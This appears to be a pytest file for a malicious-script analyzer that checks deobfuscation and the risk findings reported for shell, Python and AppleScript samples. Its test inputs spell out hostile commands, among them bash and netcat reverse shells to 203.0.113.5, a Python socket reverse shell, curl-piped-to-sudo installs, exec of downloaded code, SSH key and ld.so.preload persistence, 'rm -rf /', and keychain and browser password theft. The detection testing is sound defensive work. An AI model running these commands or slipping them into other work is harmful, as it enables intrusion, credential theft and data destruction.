import base64
import importlib.util
import marshal
import zlib
from pathlib import Path

import pytest

from deadduck.plugins.script.simplify import simplify
from tests.bench import Bench
from tests.findings import same

SH, PY, PYC = "script/shell", "script/python", "script/python-bytecode"
AS = "script/applescript"


@pytest.fixture
def bench(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Bench:
    return Bench(tmp_path, monkeypatch, "script")


@pytest.mark.parametrize(
    ("kind", "script", "expected"),
    [
        (SH, "w''get h\"\"ttp", "wget http"),
        (SH, "c\\ur\\l x", "curl x"),
        (SH, "cat${IFS}/etc/passwd", "cat /etc/passwd"),
        (SH, r"echo $'\x73\x68'", "echo 'sh'"),
        (SH, "grep '' file; x=''", "grep '' file; x=''"),
        (PY, "'lave'[::-1]", "'eval'"),
        (PY, "chr(101)+chr(0x76)+'al'", "'eval'"),
        (PY, "''.join(['e', 'val'])", "'eval'"),
        (PY, "__import__('os').system('x')", "os.system('x')"),
        (PY, "getattr(os, 'system')('x')", "os.system('x')"),
        (PY, "x = [1, 2][::-1]", "x = [1, 2][::-1]"),
    ],
)
def test_tricks_are_undone(kind: str, script: str, expected: str) -> None:
    assert simplify(script, kind) == expected


@pytest.mark.parametrize(
    ("script", "expected"),
    [
        ("#!/bin/sh\nset -e\ncp a b\nchmod +x b\n./b\n", {}),
        ("curl -O https://good.example/a.tgz\ntar xf a.tgz\n", {"Downloads something": "low"}),
        (
            "curl -fsSL https://get.example/i.sh | sudo bash",
            {"Downloads something": "low", "runs them at once": "medium"},
        ),
        (
            "cd /tmp || cd /var/run; wget http://203.0.113.5/x.arm; chmod 777 x.arm; ./x.arm",
            {"Downloads something": "low", "open to everyone": "high"},
        ),
        ("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", {"another computer control": "high"}),
        ("nc -e /bin/sh 203.0.113.5 4444", {"another computer control": "high"}),
        ("echo aGVsbG8gd29ybGQ= | base64 -d | sh", {"keeps encoded": "medium"}),
        ("echo ssh-rsa AAAA >> ~/.ssh/authorized_keys", {"adding a key": "medium"}),
        ("(crontab -l; echo x) | crontab -", {"run again by itself": "medium"}),
        ("echo /lib/a.so > /etc/ld.so.preload", {"every program load": "high"}),
        ("pkill -9 -f kdevtmpfsi", {"other attackers' programs": "high"}),
        ("./a -o stratum+tcp://pool.example:3333", {"cryptocurrency": "high"}),
        ("rm -rf /tmp/build", {}),
        ("rm -rf / --no-preserve-root", {"Deletes everything": "high"}),
        ("xattr -d com.apple.quarantine a.app", {"check a downloaded file": "medium"}),
        ("xattr -l a.app", {}),
        ("sudo spctl --master-disable", {"protection of macOS": "high"}),
        ("cp a.plist ~/Library/LaunchAgents/a.plist", {"run again by itself": "low"}),
        ("security find-generic-password -wa Chrome", {"keychain": "medium"}),
        ("dscl . -authonly ann $password", {"password is right": "high"}),
    ],
)
def test_shell(bench: Bench, script: str, expected: dict[str, str]) -> None:
    same(bench.run(script.encode(), SH).findings, expected)


@pytest.mark.parametrize(
    ("script", "expected"),
    [
        ("import json\nprint(json.dumps({'a': 1}))\n", {}),
        ("import subprocess\nsubprocess.run(['ls'])\n", {"Starts another program": "low"}),
        (
            "import requests\nexec(requests.get('https://bad.example/a').text)",
            {"Downloads code and runs it": "high", "Downloads something": "low"},
        ),
        (
            "import socket, os, pty\ns = socket.socket()\ns.connect(('203.0.113.5', 1))\n"
            "os.dup2(s.fileno(), 0)\npty.spawn('/bin/sh')",
            {"another computer control": "high"},
        ),
        (
            "p = base + r'\\User Data\\Default\\Login Data'\nCryptUnprotectData(k)",
            {"browsers keep passwords": "high"},
        ),
    ],
)
def test_python(bench: Bench, script: str, expected: dict[str, str]) -> None:
    same(bench.run(script.encode(), PY).findings, expected)


ASKS = """display dialog "Enter your password to go on" default answer "" with hidden answer
do shell script "curl http://bad.example.com/a -o a" with administrator privileges"""


def test_applescript(bench: Bench) -> None:
    expected = {
        "asks for the user's password": "high",
        "Runs commands in a shell": "low",
        "as administrator": "low",
        "Downloads something": "low",
    }
    report = bench.run(ASKS.encode(), AS)
    same(report.findings, expected)
    assert report.missed == ""
    harmless = b'tell application "Finder"\n  display dialog "Done"\nend tell'
    assert bench.run(harmless, AS).findings == {}


def test_compiled_applescript(bench: Bench) -> None:
    """Texts are kept in two forms, and the commands only as numbers."""
    texts = "dscl . authonly ann secret".encode("utf-16-be") + b"\xff\x01do shell script\x00"
    data = b"FasdUAS 1.101.10\x0e\x00\xff" + texts
    report = bench.run(data, AS)
    same(report.findings, {"password is right": "high", "Runs commands in a shell": "low"})
    assert "only the texts" in report.missed
    assert b"dscl . authonly ann secret\ndo shell script" in report.files["texts.txt"]
    bench.damage([(data, AS)], times=30)


def test_many_layers_come_off_at_once(bench: Bench) -> None:
    core = b"import os\nprint('the real code at last, which is long enough to be read')\n"
    made = core
    for _ in range(12):
        packed = base64.b64encode(zlib.compress(made))[::-1]
        made = b"exec((_)(b'" + packed + b"'))"
    made = b"_ = lambda __ : unpack(__[::-1]);" + made
    report = bench.run(made, PY)
    assert core in report.files.values()
    assert "Runs code that it keeps encoded" in " ".join(report.findings)


def test_compiled_python(bench: Bench) -> None:
    hidden = base64.b64encode(b"print('something that is hidden here')").decode()
    source = f"import base64\ndef go():\n    exec(base64.b64decode('{hidden}'))\n"
    code = marshal.dumps(compile(source, "tool.py", "exec"))
    report = bench.run(importlib.util.MAGIC_NUMBER + bytes(12) + code, PYC)
    same(report.findings, {"Runs code that it keeps encoded": "high", "Hides text": "low"})
    assert report.files["decoded-1.txt"] == b"print('something that is hidden here')"
    assert b"def go" in report.files["names-and-texts.txt"]
    assert report.facts["source_name"] == "tool.py"
    [finding, _] = report.raw["findings"]
    assert finding["evidence"][0]["start"] > 16, "the place of the function, not of the file"


def test_damaged_python_is_answered(bench: Bench) -> None:
    code = marshal.dumps(compile("def f(a):\n    return a.b('text', b'more')\n", "a.py", "exec"))
    bench.damage([(importlib.util.MAGIC_NUMBER + bytes(12) + code, PYC)], times=200)
